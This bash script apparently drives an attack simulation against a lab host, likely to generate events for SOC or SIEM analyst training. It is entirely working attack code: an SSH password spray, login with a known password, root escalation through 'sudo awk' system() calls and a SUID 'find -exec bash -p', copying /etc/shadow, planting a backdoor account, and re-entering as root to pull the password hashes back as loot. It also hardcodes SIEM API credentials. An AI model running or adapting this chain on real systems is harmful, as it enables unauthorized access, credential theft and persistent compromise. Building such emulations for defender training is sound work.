#!/bin/bash
TARGET=target
VICTIM=empEMPNUM;  VPW=Password123
BDUSER=svc-EMPNUM
NSP=NSPRAY
DIV=1; [ -f /home/ubuntu/.fast ] && DIV=4
nap() { sleep $(( $1 / DIV )); }
OPTS="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5 \
-o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1"
KOPTS="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5 \
-o PreferredAuthentications=publickey -o IdentitiesOnly=yes -o PasswordAuthentication=no -i /home/ubuntu/.ssh/bk"
run_v() { sshpass -p "$VPW" ssh $OPTS "$VICTIM@$TARGET" "$1" 2>/dev/null; }
as_root() {
  local f=/tmp/.u$RANDOM
  sshpass -p "$VPW" scp $OPTS "$1" "$VICTIM@$TARGET:$f" 2>/dev/null
  run_v "sudo -n awk 'BEGIN{system(\"bash $f 2>/dev/null; rm -f $f\")}'"
}
decoy_list() {
  local n=$1 k=1 got=0 name
  while [ "$got" -lt "$n" ]; do
    name=$(printf 'emp%04d' $(( (EMPNUM + k*37) % 9000 + 1000 )))
    k=$((k+1))
    [ "$name" = "$VICTIM" ] && continue
    echo "$name"; got=$((got+1))
  done
}
log() { echo "$(date +%H:%M:%S) $*"; }

for i in $(seq 1 120); do
  curl -sk -m 5 -u 'soc-tool:Soc.Tool.2026!' -X POST \
    https://172.20.0.20:55000/security/user/authenticate 2>/dev/null | grep -q '"token"' && break
  sleep 10
done
log "siem san sang sau $((i*10))s"
nap 120

log "stage0 spray NSP=$NSP"
for u in $(decoy_list $((NSP - 1))); do
  sshpass -p "$VPW" ssh $OPTS "$u@$TARGET" true 2>/dev/null
  sleep $(( (25 + RANDOM % 11) / DIV ))
done
log "stage1 access"
until run_v "id >/dev/null 2>&1"; do sleep 5; done

nap 120
log "stage2 discovery"
run_v "sudo -n -l >/dev/null 2>&1; find / -perm -4000 -type f 2>/dev/null >/dev/null"

nap 120
log "stage3 escalation"
for i in $(seq 1 12); do
  run_v "sudo -n awk 'BEGIN{system(\"id > /tmp/.rootproof 2>/dev/null; chmod 644 /tmp/.rootproof 2>/dev/null; echo escalated_via_sudo_awk >> /root/.breach 2>/dev/null\")}'"
  run_v "test -s /tmp/.rootproof" && break
  sleep 10
done
run_v "find /etc/hostname -exec /bin/bash -p -c 'echo also_escalated_via_suid_find >> /root/.breach' \;"

nap 120
log "stage4 cred"
CF="/tmp/.$(tr -dc 'a-z0-9' </dev/urandom | head -c 8)-cache"
cat > /tmp/s4.sh <<S4
cp /etc/shadow $CF && chmod 644 $CF
printf 'CRED_FILE=%s\nCRED_TIME=%s\n' '$CF' "\$(date +%H:%M)" >> /root/.soc_truth
S4
for i in $(seq 1 10); do
  as_root /tmp/s4.sh
  run_v "test -s $CF" && break
  sleep 10
done
rm -f /tmp/s4.sh

nap 120
log "stage5 persist"
for i in $(seq 1 15); do
  sshpass -p "$VPW" scp $OPTS /home/ubuntu/plant.sh "$VICTIM@$TARGET:/tmp/plant.sh" 2>/dev/null
  run_v "sudo -n awk 'BEGIN{system(\"bash /tmp/plant.sh 2>/dev/null\")}'"
  run_v "id $BDUSER >/dev/null 2>&1" && break
  sleep 20
done

nap 120
log "stage6 reentry"
for i in $(seq 1 15); do
  ssh $KOPTS "root@$TARGET" "cat $CF" > /home/ubuntu/loot-shadow.txt 2>/dev/null && [ -s /home/ubuntu/loot-shadow.txt ] && break
  sleep 15
done
ssh $KOPTS "root@$TARGET" "echo 'READY - su co da xay ra, ca truc bat dau' > /var/run/soc-ca-truc; chmod 644 /var/run/soc-ca-truc" 2>/dev/null
touch /home/ubuntu/.chain_done
log "chain done"

while true; do sleep 3600; done
